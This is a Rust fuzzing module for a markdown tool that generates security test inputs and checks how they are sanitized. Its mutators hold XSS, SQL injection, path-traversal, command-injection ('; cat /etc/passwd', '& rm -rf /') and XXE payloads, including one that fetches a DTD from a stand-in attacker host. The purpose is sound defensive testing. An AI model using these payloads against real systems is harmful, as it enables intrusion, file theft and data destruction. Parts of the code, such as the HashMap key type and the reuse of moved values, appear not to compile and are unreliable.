/// Fuzzing and Property-Based Security Testing for LightningMD
/// Provides comprehensive fuzzing capabilities and property-based testing
/// to discover security vulnerabilities and edge cases.

use crate::error::*;
use crate::security::policy::{PolicyViolation, ViolationSeverity, ViolationCategory};
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};
use std::time::{Duration, Instant};

/// Fuzzing configuration
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FuzzingConfig {
    /// Maximum execution time per test case
    pub timeout: Duration,
    /// Maximum memory usage per test case
    pub max_memory_mb: u64,
    /// Number of iterations for each fuzzing strategy
    pub iterations: u32,
    /// Maximum input size in bytes
    pub max_input_size: usize,
    /// Minimum input size in bytes
    pub min_input_size: usize,
    /// Enable crash detection
    pub detect_crashes: bool,
    /// Enable memory leak detection
    pub detect_memory_leaks: bool,
    /// Enable infinite loop detection
    pub detect_infinite_loops: bool,
    /// Coverage-guided fuzzing
    pub coverage_guided: bool,
    /// Mutation strategies to use
    pub mutation_strategies: Vec<MutationStrategy>,
}

impl Default for FuzzingConfig {
    fn default() -> Self {
        Self {
            timeout: Duration::from_secs(10),
            max_memory_mb: 100,
            iterations: 1000,
            max_input_size: 1024 * 1024, // 1MB
            min_input_size: 1,
            detect_crashes: true,
            detect_memory_leaks: true,
            detect_infinite_loops: true,
            coverage_guided: false,
            mutation_strategies: vec![
                MutationStrategy::Random,
                MutationStrategy::Boundary,
                MutationStrategy::XssPayload,
                MutationStrategy::Unicode,
                MutationStrategy::LargeInput,
                MutationStrategy::Malformed,
            ],
        }
    }
}

/// Mutation strategies for fuzzing
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub enum MutationStrategy {
    /// Random character insertion/deletion/modification
    Random,
    /// Boundary value testing (edge cases)
    Boundary,
    /// XSS payload injection
    XssPayload,
    /// Unicode and encoding variations
    Unicode,
    /// Large input generation
    LargeInput,
    /// Malformed input generation
    Malformed,
    /// SQL injection patterns
    SqlInjection,
    /// Path traversal patterns
    PathTraversal,
    /// Command injection patterns
    CommandInjection,
    /// XML/HTML injection patterns
    XmlInjection,
}

/// Fuzzing test case
#[derive(Debug, Clone)]
pub struct FuzzTestCase {
    /// Test input
    pub input: String,
    /// Strategy used to generate this input
    pub strategy: MutationStrategy,
    /// Expected outcome
    pub expected_outcome: TestOutcome,
    /// Metadata about the test case
    pub metadata: HashMap<String, String>,
}

/// Expected test outcome
#[derive(Debug, Clone, PartialEq)]
pub enum TestOutcome {
    /// Test should pass without issues
    Pass,
    /// Test should be blocked/sanitized
    Block,
    /// Test should trigger specific security controls
    Trigger,
    /// Test outcome is unknown
    Unknown,
}

/// Fuzzing result
#[derive(Debug, Clone)]
pub struct FuzzResult {
    /// Test case that was executed
    pub test_case: FuzzTestCase,
    /// Execution time
    pub execution_time: Duration,
    /// Memory usage in bytes
    pub memory_usage: u64,
    /// Whether the test passed
    pub passed: bool,
    /// Violations found
    pub violations: Vec<PolicyViolation>,
    /// Crash information if any
    pub crash_info: Option<CrashInfo>,
    /// Coverage information
    pub coverage: Option<CoverageInfo>,
}

/// Crash information
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CrashInfo {
    /// Type of crash
    pub crash_type: CrashType,
    /// Error message
    pub message: String,
    /// Stack trace if available
    pub stack_trace: Option<String>,
    /// Memory dump if available
    pub memory_dump: Option<String>,
}

/// Types of crashes
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub enum CrashType {
    /// Segmentation fault
    SegmentationFault,
    /// Stack overflow
    StackOverflow,
    /// Heap overflow
    HeapOverflow,
    /// Out of memory
    OutOfMemory,
    /// Infinite loop
    InfiniteLoop,
    /// Panic/assertion failure
    Panic,
    /// Timeout
    Timeout,
    /// Unknown crash
    Unknown,
}

/// Coverage information
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CoverageInfo {
    /// Lines covered
    pub lines_covered: HashSet<u32>,
    /// Branches covered
    pub branches_covered: HashSet<u32>,
    /// Functions covered
    pub functions_covered: HashSet<String>,
    /// Coverage percentage
    pub coverage_percentage: f64,
}

/// Fuzzing engine
pub struct FuzzingEngine {
    config: FuzzingConfig,
    /// Generated test cases
    test_cases: Vec<FuzzTestCase>,
    /// Mutation generators
    generators: HashMap<MutationStrategy, Box<dyn MutationGenerator>>,
}

impl FuzzingEngine {
    /// Create a new fuzzing engine
    pub fn new(config: FuzzingConfig) -> Self {
        let mut generators: HashMap<MutationStrategy, Box<dyn MutationGenerator>> = HashMap::new();
        
        generators.insert(MutationStrategy::Random, Box::new(RandomMutator::new()));
        generators.insert(MutationStrategy::Boundary, Box::new(BoundaryMutator::new()));
        generators.insert(MutationStrategy::XssPayload, Box::new(XssPayloadMutator::new()));
        generators.insert(MutationStrategy::Unicode, Box::new(UnicodeMutator::new()));
        generators.insert(MutationStrategy::LargeInput, Box::new(LargeInputMutator::new()));
        generators.insert(MutationStrategy::Malformed, Box::new(MalformedMutator::new()));
        generators.insert(MutationStrategy::SqlInjection, Box::new(SqlInjectionMutator::new()));
        generators.insert(MutationStrategy::PathTraversal, Box::new(PathTraversalMutator::new()));
        generators.insert(MutationStrategy::CommandInjection, Box::new(CommandInjectionMutator::new()));
        generators.insert(MutationStrategy::XmlInjection, Box::new(XmlInjectionMutator::new()));

        Self {
            config,
            test_cases: Vec::new(),
            generators,
        }
    }

    /// Generate test cases for fuzzing
    pub fn generate_test_cases(&mut self, seed_inputs: &[&str]) -> LMDResult<()> {
        self.test_cases.clear();

        for strategy in &self.config.mutation_strategies {
            if let Some(generator) = self.generators.get(strategy) {
                for seed in seed_inputs {
                    for _ in 0..self.config.iterations {
                        let test_case = generator.generate_test_case(seed, &self.config)?;
                        self.test_cases.push(test_case);
                    }
                }
            }
        }

        Ok(())
    }

    /// Execute fuzzing tests
    pub fn execute_tests<F>(&self, mut test_function: F) -> LMDResult<FuzzingReport>
    where
        F: FnMut(&str) -> LMDResult<String>,
    {
        let mut results = Vec::new();
        let mut crashes = Vec::new();
        let mut total_violations = 0;
        let start_time = Instant::now();

        for test_case in &self.test_cases {
            let case_start = Instant::now();
            
            // Execute test with timeout
            let result = match self.execute_single_test(&test_case, &mut test_function) {
                Ok(mut result) => {
                    result.execution_time = case_start.elapsed();
                    if !result.violations.is_empty() {
                        total_violations += result.violations.len();
                    }
                    result
                }
                Err(e) => {
                    // Handle execution errors
                    let crash_info = CrashInfo {
                        crash_type: CrashType::Unknown,
                        message: e.to_string(),
                        stack_trace: None,
                        memory_dump: None,
                    };
                    crashes.push(crash_info.clone());
                    
                    FuzzResult {
                        test_case: test_case.clone(),
                        execution_time: case_start.elapsed(),
                        memory_usage: 0,
                        passed: false,
                        violations: vec![PolicyViolation {
                            severity: ViolationSeverity::Critical,
                            category: ViolationCategory::InputValidation,
                            message: format!("Fuzzing test crashed: {}", e),
                            recommendation: "Investigate crash and fix input handling".to_string(),
                            location: Some("fuzzing_engine".to_string()),
                        }],
                        crash_info: Some(crash_info),
                        coverage: None,
                    }
                }
            };

            results.push(result);
        }

        let total_time = start_time.elapsed();

        Ok(FuzzingReport {
            config: self.config.clone(),
            results,
            crashes,
            summary: FuzzingSummary {
                total_tests: self.test_cases.len(),
                passed_tests: results.iter().filter(|r| r.passed).count(),
                failed_tests: results.iter().filter(|r| !r.passed).count(),
                total_violations,
                total_crashes: crashes.len(),
                execution_time: total_time,
                coverage_percentage: self.calculate_coverage(&results),
            },
        })
    }

    /// Execute a single fuzzing test
    fn execute_single_test<F>(&self, test_case: &FuzzTestCase, test_function: &mut F) -> LMDResult<FuzzResult>
    where
        F: FnMut(&str) -> LMDResult<String>,
    {
        let start_time = Instant::now();
        
        // Execute the test function
        let result = test_function(&test_case.input);
        let execution_time = start_time.elapsed();

        // Check for timeout
        if execution_time > self.config.timeout {
            return Ok(FuzzResult {
                test_case: test_case.clone(),
                execution_time,
                memory_usage: 0,
                passed: false,
                violations: vec![PolicyViolation {
                    severity: ViolationSeverity::High,
                    category: ViolationCategory::InputValidation,
                    message: "Test execution timed out".to_string(),
                    recommendation: "Optimize input processing to prevent timeouts".to_string(),
                    location: Some("timeout_detection".to_string()),
                }],
                crash_info: Some(CrashInfo {
                    crash_type: CrashType::Timeout,
                    message: format!("Test timed out after {:?}", execution_time),
                    stack_trace: None,
                    memory_dump: None,
                }),
                coverage: None,
            });
        }

        // Analyze the result
        let violations = self.analyze_result(&test_case.input, &result)?;
        let passed = violations.is_empty();

        Ok(FuzzResult {
            test_case: test_case.clone(),
            execution_time,
            memory_usage: 0, // TODO: Implement memory usage tracking
            passed,
            violations,
            crash_info: None,
            coverage: None, // TODO: Implement coverage tracking
        })
    }

    /// Analyze test result for security violations
    fn analyze_result(&self, input: &str, output: &LMDResult<String>) -> LMDResult<Vec<PolicyViolation>> {
        let mut violations = Vec::new();

        match output {
            Ok(output_str) => {
                // Check if input was properly sanitized
                if self.contains_dangerous_content(input) && self.contains_dangerous_content(output_str) {
                    violations.push(PolicyViolation {
                        severity: ViolationSeverity::Critical,
                        category: ViolationCategory::XssProtection,
                        message: "Dangerous content not properly sanitized".to_string(),
                        recommendation: "Implement proper input sanitization".to_string(),
                        location: Some("output_analysis".to_string()),
                    });
                }

                // Check for information disclosure
                if output_str.contains("Error:") || output_str.contains("Exception:") {
                    violations.push(PolicyViolation {
                        severity: ViolationSeverity::Medium,
                        category: ViolationCategory::InputValidation,
                        message: "Error information disclosed in output".to_string(),
                        recommendation: "Implement proper error handling".to_string(),
                        location: Some("error_disclosure".to_string()),
                    });
                }
            }
            Err(_) => {
                // Test function failed - this might indicate a vulnerability
                violations.push(PolicyViolation {
                    severity: ViolationSeverity::High,
                    category: ViolationCategory::InputValidation,
                    message: "Input caused processing failure".to_string(),
                    recommendation: "Implement robust input validation".to_string(),
                    location: Some("processing_failure".to_string()),
                });
            }
        }

        Ok(violations)
    }

    /// Check if content contains dangerous patterns
    fn contains_dangerous_content(&self, content: &str) -> bool {
        let dangerous_patterns = [
            "<script",
            "javascript:",
            "vbscript:",
            "data:text/html",
            "eval(",
            "setTimeout(",
            "setInterval(",
            "Function(",
            "onclick=",
            "onload=",
            "onerror=",
        ];

        for pattern in &dangerous_patterns {
            if content.to_lowercase().contains(pattern) {
                return true;
            }
        }

        false
    }

    /// Calculate coverage percentage from results
    fn calculate_coverage(&self, results: &[FuzzResult]) -> f64 {
        // TODO: Implement proper coverage calculation
        // For now, return a simple metric based on test diversity
        let unique_strategies: HashSet<_> = results.iter()
            .map(|r| &r.test_case.strategy)
            .collect();
        
        (unique_strategies.len() as f64 / self.config.mutation_strategies.len() as f64) * 100.0
    }
}

/// Fuzzing report
#[derive(Debug)]
pub struct FuzzingReport {
    pub config: FuzzingConfig,
    pub results: Vec<FuzzResult>,
    pub crashes: Vec<CrashInfo>,
    pub summary: FuzzingSummary,
}

/// Fuzzing summary statistics
#[derive(Debug, Serialize, Deserialize)]
pub struct FuzzingSummary {
    pub total_tests: usize,
    pub passed_tests: usize,
    pub failed_tests: usize,
    pub total_violations: usize,
    pub total_crashes: usize,
    pub execution_time: Duration,
    pub coverage_percentage: f64,
}

/// Trait for mutation generators
pub trait MutationGenerator {
    fn generate_test_case(&self, seed: &str, config: &FuzzingConfig) -> LMDResult<FuzzTestCase>;
}

/// Random mutation generator
pub struct RandomMutator {
    rng: std::cell::RefCell<fastrand::Rng>,
}

impl RandomMutator {
    pub fn new() -> Self {
        Self {
            rng: std::cell::RefCell::new(fastrand::Rng::new()),
        }
    }
}

impl MutationGenerator for RandomMutator {
    fn generate_test_case(&self, seed: &str, config: &FuzzingConfig) -> LMDResult<FuzzTestCase> {
        let mut rng = self.rng.borrow_mut();
        let mut input = seed.to_string();
        
        // Randomly mutate the input
        for _ in 0..rng.usize(1..=10) {
            match rng.usize(0..4) {
                0 => {
                    // Insert random character
                    let pos = rng.usize(0..=input.len());
                    let ch = rng.char('!'..='~');
                    input.insert(pos, ch);
                }
                1 => {
                    // Delete random character
                    if !input.is_empty() {
                        let pos = rng.usize(0..input.len());
                        input.remove(pos);
                    }
                }
                2 => {
                    // Replace random character
                    if !input.is_empty() {
                        let pos = rng.usize(0..input.len());
                        let ch = rng.char('!'..='~');
                        input.replace_range(pos..pos+1, &ch.to_string());
                    }
                }
                3 => {
                    // Duplicate substring
                    if !input.is_empty() {
                        let start = rng.usize(0..input.len());
                        let end = rng.usize(start..=input.len().min(start + 10));
                        let substring = input[start..end].to_string();
                        let pos = rng.usize(0..=input.len());
                        input.insert_str(pos, &substring);
                    }
                }
                _ => {}
            }
        }

        // Ensure input size is within limits
        if input.len() > config.max_input_size {
            input.truncate(config.max_input_size);
        }

        Ok(FuzzTestCase {
            input,
            strategy: MutationStrategy::Random,
            expected_outcome: TestOutcome::Unknown,
            metadata: HashMap::new(),
        })
    }
}

/// Boundary value mutation generator
pub struct BoundaryMutator;

impl BoundaryMutator {
    pub fn new() -> Self {
        Self
    }
}

impl MutationGenerator for BoundaryMutator {
    fn generate_test_case(&self, _seed: &str, config: &FuzzingConfig) -> LMDResult<FuzzTestCase> {
        let boundary_values = vec![
            "".to_string(),
            "a".to_string(),
            "A".repeat(config.max_input_size),
            "0".to_string(),
            "-1".to_string(),
            "2147483647".to_string(),
            "-2147483648".to_string(),
            "null".to_string(),
            "undefined".to_string(),
            "\0".to_string(),
            "\n".to_string(),
            "\r\n".to_string(),
            "\t".to_string(),
            " ".to_string(),
            "  ".to_string(),
        ];

        let mut rng = fastrand::Rng::new();
        let input = boundary_values[rng.usize(0..boundary_values.len())].clone();

        Ok(FuzzTestCase {
            input,
            strategy: MutationStrategy::Boundary,
            expected_outcome: TestOutcome::Unknown,
            metadata: HashMap::new(),
        })
    }
}

/// XSS payload mutation generator
pub struct XssPayloadMutator;

impl XssPayloadMutator {
    pub fn new() -> Self {
        Self
    }
}

impl MutationGenerator for XssPayloadMutator {
    fn generate_test_case(&self, seed: &str, _config: &FuzzingConfig) -> LMDResult<FuzzTestCase> {
        let xss_payloads = vec![
            "<script>alert('xss')</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<iframe src=javascript:alert(1)>",
            "<body onload=alert(1)>",
            "<input autofocus onfocus=alert(1)>",
            "javascript:alert('xss')",
            "vbscript:msgbox('xss')",
            "data:text/html,<script>alert('xss')</script>",
            "' onmouseover='alert(1)'",
            "\" onload=\"alert(1)\"",
            "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
            "<img src=# style=\"-moz-binding:url(data:text/xml;base64,PHhtbCB2ZXJzaW9uPSIxLjAiPz4KPGJpbmRpbmdzIHhtbG5zPSJodHRwOi8vd3d3Lm1vemlsbGEub3JnL3hibCI+CiAgPGJpbmRpbmcgaWQ9ImxvYWRlciI+CiAgICA8aW1wbGVtZW50YXRpb24+CiAgICAgIDxjb25zdHJ1Y3Rvcj4KICAgICAgICBhbGVydCgnWFNTJyk7CiAgICAgIDwvY29uc3RydWN0b3I+CiAgICA8L2ltcGxlbWVudGF0aW9uPgogIDwvYmluZGluZz4KPC9iaW5kaW5ncz4=\")>",
            "%3Cscript%3Ealert%28%27xss%27%29%3C%2Fscript%3E",
            "&lt;script&gt;alert(&#39;xss&#39;)&lt;/script&gt;",
        ];

        let mut rng = fastrand::Rng::new();
        let payload = xss_payloads[rng.usize(0..xss_payloads.len())];
        
        // Combine with seed input
        let input = if seed.is_empty() {
            payload.to_string()
        } else {
            format!("{}{}", seed, payload)
        };

        Ok(FuzzTestCase {
            input,
            strategy: MutationStrategy::XssPayload,
            expected_outcome: TestOutcome::Block,
            metadata: HashMap::new(),
        })
    }
}

/// Unicode mutation generator
pub struct UnicodeMutator;

impl UnicodeMutator {
    pub fn new() -> Self {
        Self
    }
}

impl MutationGenerator for UnicodeMutator {
    fn generate_test_case(&self, seed: &str, _config: &FuzzingConfig) -> LMDResult<FuzzTestCase> {
        let unicode_chars = vec![
            '\u{0000}', // Null
            '\u{000A}', // Line Feed
            '\u{000D}', // Carriage Return
            '\u{0020}', // Space
            '\u{00A0}', // Non-breaking space
            '\u{FEFF}', // Byte Order Mark
            '\u{200B}', // Zero width space
            '\u{200C}', // Zero width non-joiner
            '\u{200D}', // Zero width joiner
            '\u{2028}', // Line separator
            '\u{2029}', // Paragraph separator
            '\u{FFFD}', // Replacement character
            '\u{1F600}', // Emoji
            '\u{1F4A9}', // Emoji
        ];

        let mut rng = fastrand::Rng::new();
        let mut input = seed.to_string();
        
        // Insert random unicode characters
        for _ in 0..rng.usize(1..=5) {
            let pos = rng.usize(0..=input.len());
            let ch = unicode_chars[rng.usize(0..unicode_chars.len())];
            input.insert(pos, ch);
        }

        Ok(FuzzTestCase {
            input,
            strategy: MutationStrategy::Unicode,
            expected_outcome: TestOutcome::Unknown,
            metadata: HashMap::new(),
        })
    }
}

/// Large input mutation generator
pub struct LargeInputMutator;

impl LargeInputMutator {
    pub fn new() -> Self {
        Self
    }
}

impl MutationGenerator for LargeInputMutator {
    fn generate_test_case(&self, seed: &str, config: &FuzzingConfig) -> LMDResult<FuzzTestCase> {
        let mut rng = fastrand::Rng::new();
        let target_size = rng.usize(config.max_input_size / 2..=config.max_input_size);
        
        let mut input = seed.repeat((target_size / seed.len().max(1)) + 1);
        input.truncate(target_size);

        Ok(FuzzTestCase {
            input,
            strategy: MutationStrategy::LargeInput,
            expected_outcome: TestOutcome::Unknown,
            metadata: [("size".to_string(), target_size.to_string())].iter().cloned().collect(),
        })
    }
}

/// Malformed input mutation generator
pub struct MalformedMutator;

impl MalformedMutator {
    pub fn new() -> Self {
        Self
    }
}

impl MutationGenerator for MalformedMutator {
    fn generate_test_case(&self, seed: &str, _config: &FuzzingConfig) -> LMDResult<FuzzTestCase> {
        let malformed_patterns = vec![
            "<>",
            "</>",
            "<<>>",
            "<script></script>",
            "<script><script>",
            "</script></script>",
            "<img>",
            "<img src=>",
            "<img src='' onerror=>",
            "<!-- comment -->",
            "<!DOCTYPE html>",
            "&amp;",
            "&#39;",
            "&#x27;",
            "&#x3C;",
            "&#x3E;",
            "&#x22;",
            "&#x26;",
        ];

        let mut rng = fastrand::Rng::new();
        let pattern = malformed_patterns[rng.usize(0..malformed_patterns.len())];
        
        let input = if seed.is_empty() {
            pattern.to_string()
        } else {
            format!("{}{}", seed, pattern)
        };

        Ok(FuzzTestCase {
            input,
            strategy: MutationStrategy::Malformed,
            expected_outcome: TestOutcome::Unknown,
            metadata: HashMap::new(),
        })
    }
}

// Implement other mutators similarly...
macro_rules! impl_simple_mutator {
    ($name:ident, $strategy:expr, $patterns:expr) => {
        pub struct $name;
        
        impl $name {
            pub fn new() -> Self {
                Self
            }
        }
        
        impl MutationGenerator for $name {
            fn generate_test_case(&self, seed: &str, _config: &FuzzingConfig) -> LMDResult<FuzzTestCase> {
                let patterns = $patterns;
                let mut rng = fastrand::Rng::new();
                let pattern = patterns[rng.usize(0..patterns.len())];
                
                let input = if seed.is_empty() {
                    pattern.to_string()
                } else {
                    format!("{}{}", seed, pattern)
                };

                Ok(FuzzTestCase {
                    input,
                    strategy: $strategy,
                    expected_outcome: TestOutcome::Block,
                    metadata: HashMap::new(),
                })
            }
        }
    };
}

impl_simple_mutator!(SqlInjectionMutator, MutationStrategy::SqlInjection, vec![
    "' OR '1'='1",
    "' OR 1=1--",
    "' UNION SELECT * FROM users--",
    "'; DROP TABLE users; --",
    "' OR '1'='1' /*",
    "admin'--",
    "admin'/*",
    "' OR 1=1#",
    "' OR 'x'='x",
    "1' OR '1'='1",
]);

impl_simple_mutator!(PathTraversalMutator, MutationStrategy::PathTraversal, vec![
    "../",
    "../../",
    "../../../",
    "..\\",
    "..\\..\\",
    "%2e%2e%2f",
    "%2e%2e%2f%2e%2e%2f",
    "....//",
    "....\\\\",
    "/etc/passwd",
    "C:\\Windows\\System32\\",
]);

impl_simple_mutator!(CommandInjectionMutator, MutationStrategy::CommandInjection, vec![
    "; cat /etc/passwd",
    "| cat /etc/passwd",
    "& cat /etc/passwd",
    "&& cat /etc/passwd",
    "|| cat /etc/passwd",
    "`cat /etc/passwd`",
    "$(cat /etc/passwd)",
    "; ls -la",
    "| ls -la",
    "& rm -rf /",
]);

impl_simple_mutator!(XmlInjectionMutator, MutationStrategy::XmlInjection, vec![
    "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>",
    "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM \"http://evil.example.com/evil.dtd\"> %xxe;]>",
    "<!---->",
    "<![CDATA[]]>",
    "<?xml-stylesheet type=\"text/xsl\" href=\"evil.xsl\"?>",
    "<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///dev/random\">]><foo>&xxe;</foo>",
]);

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_fuzzing_config_default() {
        let config = FuzzingConfig::default();
        assert_eq!(config.iterations, 1000);
        assert!(config.detect_crashes);
        assert!(!config.mutation_strategies.is_empty());
    }

    #[test]
    fn test_random_mutator() {
        let mutator = RandomMutator::new();
        let config = FuzzingConfig::default();
        let test_case = mutator.generate_test_case("hello", &config).unwrap();
        
        assert_eq!(test_case.strategy, MutationStrategy::Random);
        assert!(!test_case.input.is_empty());
    }

    #[test]
    fn test_xss_payload_mutator() {
        let mutator = XssPayloadMutator::new();
        let config = FuzzingConfig::default();
        let test_case = mutator.generate_test_case("", &config).unwrap();
        
        assert_eq!(test_case.strategy, MutationStrategy::XssPayload);
        assert_eq!(test_case.expected_outcome, TestOutcome::Block);
        assert!(test_case.input.contains("script") || test_case.input.contains("alert"));
    }

    #[test]
    fn test_fuzzing_engine_creation() {
        let config = FuzzingConfig::default();
        let engine = FuzzingEngine::new(config);
        assert!(!engine.generators.is_empty());
    }

    #[test]
    fn test_dangerous_content_detection() {
        let config = FuzzingConfig::default();
        let engine = FuzzingEngine::new(config);
        
        assert!(engine.contains_dangerous_content("<script>alert(1)</script>"));
        assert!(engine.contains_dangerous_content("javascript:alert(1)"));
        assert!(!engine.contains_dangerous_content("hello world"));
    }
}